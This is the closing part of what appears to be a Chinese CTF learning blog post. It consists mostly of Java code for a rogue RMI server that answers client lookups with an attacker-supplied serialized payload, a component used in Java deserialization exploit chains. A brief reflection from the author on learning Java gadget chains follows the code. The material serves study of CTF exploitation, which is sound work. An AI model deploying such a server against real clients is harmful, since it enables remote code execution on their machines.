 Throwable var6 = null;

 try {
 int magic = in.readInt();
 short version = in.readShort();
 if (magic == 1246907721 && version == 2) {
 OutputStream sockOut = s.getOutputStream();
 BufferedOutputStream bufOut = new BufferedOutputStream(sockOut);
 DataOutputStream out = new DataOutputStream(bufOut);
 Throwable var12 = null;

 try {
 byte protocol = in.readByte();
 switch (protocol) {
 case 75:
 out.writeByte(78);
 if (remote.getHostName() != null) {
 out.writeUTF(remote.getHostName());
 } else {
 out.writeUTF(remote.getAddress().toString());
 }

 out.writeInt(remote.getPort());
 out.flush();
 in.readUTF();
 in.readInt();
 case 76:
 this.doMessage(s, in, out);
 bufOut.flush();
 out.flush();
 break;
 case 77:
 default:
 log.info("[RMI Server] Unsupported protocol");
 s.close();
 }
 } catch (Throwable var88) {
 var12 = var88;
 throw var88;
 } finally {
 if (out != null) {
 if (var12 != null) {
 try {
 out.close();
 } catch (Throwable var87) {
 var12.addSuppressed(var87);
 }
 } else {
 out.close();
 }
 }

 }
 } else {
 s.close();
 }
 } catch (Throwable var90) {
 var6 = var90;
 throw var90;
 } finally {
 if (in != null) {
 if (var6 != null) {
 try {
 in.close();
 } catch (Throwable var86) {
 var6.addSuppressed(var86);
 }
 } else {
 in.close();
 }
 }

 }
 } catch (InterruptedException var92) {
 return;
 } catch (Exception e) {
 e.printStackTrace(System.err);
 } finally {
 log.info("[RMI Server] Closing connection");
 s.close();
 }
 }

 return;
 } finally {
 if (s != null) {
 s.close();
 }

 if (this.ss != null) {
 this.ss.close();
 }

 }
 } catch (SocketException var96) {
 } catch (Exception e) {
 e.printStackTrace(System.err);
 }

 }

 private void doMessage(Socket s, DataInputStream in, DataOutputStream out) throws Exception {
 log.info("[RMI Server] Reading message...");
 int op = in.read();
 switch (op) {
 case 80:
 this.doCall(s, in, out);
 break;
 case 81:
 case 83:
 default:
 throw new IOException("unknown transport op " + op);
 case 82:
 out.writeByte(83);
 break;
 case 84:
 UID.read(in);
 }

 s.close();
 }

 private void doCall(Socket s, DataInputStream in, DataOutputStream out) throws Exception {
 ObjectInputStream ois = new ObjectInputStream(in) {
 protected Class<?> resolveClass(ObjectStreamClass desc) throws IOException {
 if ("[Ljava.rmi.server.ObjID;".equals(desc.getName())) {
 return ObjID[].class;
 } else if ("java.rmi.server.ObjID".equals(desc.getName())) {
 return ObjID.class;
 } else if ("java.rmi.server.UID".equals(desc.getName())) {
 return UID.class;
 } else if ("java.lang.String".equals(desc.getName())) {
 return String.class;
 } else {
 throw new IOException("Not allowed to read object");
 }
 }
 };

 ObjID read;
 try {
 read = ObjID.read(ois);
 } catch (IOException e) {
 throw new MarshalException("unable to read objID", e);
 }

 if (read.hashCode() == 2) {
 handleDGC(ois);
 } else if (read.hashCode() == 0) {
 if (this.handleRMI(s, ois, out)) {
 this.hadConnection = true;
 synchronized(this.waitLock) {
 this.waitLock.notifyAll();
 return;
 }
 }

 s.close();
 }

 }

 private boolean handleRMI(Socket s, ObjectInputStream ois, DataOutputStream out) throws Exception {
 int method = ois.readInt();
 ois.readLong();
 if (method != 2) {
 return false;
 } else {
 String object = (String)ois.readObject();
 out.writeByte(81);

 Object obj;
 try (ObjectOutputStream oos = new MarshalOutputStream(out, "evil")) {
 oos.writeByte(1);
 (new UID()).write(oos);
 String path = "/" + object;
 log.info("[RMI Server] Send payloadData for " + path);
 new Object();
 obj = PayloadGenerator.getPayload();//替换为序列化数据
 oos.writeObject(obj);
 oos.flush();
 out.flush();
 return true;
 }
 }
 }
 private static void handleDGC(ObjectInputStream ois) throws IOException, ClassNotFoundException {
 ois.readInt();
 ois.readLong();
 }
 static final class MarshalOutputStream extends ObjectOutputStream {
 private String sendUrl;

 public MarshalOutputStream(OutputStream out, String u) throws IOException {
 super(out);
 this.sendUrl = u;
 }

 MarshalOutputStream(OutputStream out) throws IOException {
 super(out);
 }

 protected void annotateClass(Class<?> cl) throws IOException {
 if (this.sendUrl != null) {
 this.writeObject(this.sendUrl);
 } else if (!(cl.getClassLoader() instanceof URLClassLoader)) {
 this.writeObject((Object)null);
 } else {
 URL[] us = ((URLClassLoader)cl.getClassLoader()).getURLs();
 String cb = "";

 for(URL u : us) {
 cb = cb + u.toString();
 }

 this.writeObject(cb);
 }

 }

 protected void annotateProxyClass(Class<?> cl) throws IOException {
 this.annotateClass(cl);
 }
 }

}
```

## Something Else

上面 java 的内容都是跟着大佬的文章和 wp 来的，其实能感觉到自己对这些东西的理解还不是很深，每次做到 java 链子题的时候都一直不敢尝试，当然也有对搭环境也比较陌生等等原因。不过也确实在一点点学习中，希望早日能够量变产生质变，把 java 这一块的思维方式搞清楚

### 公告
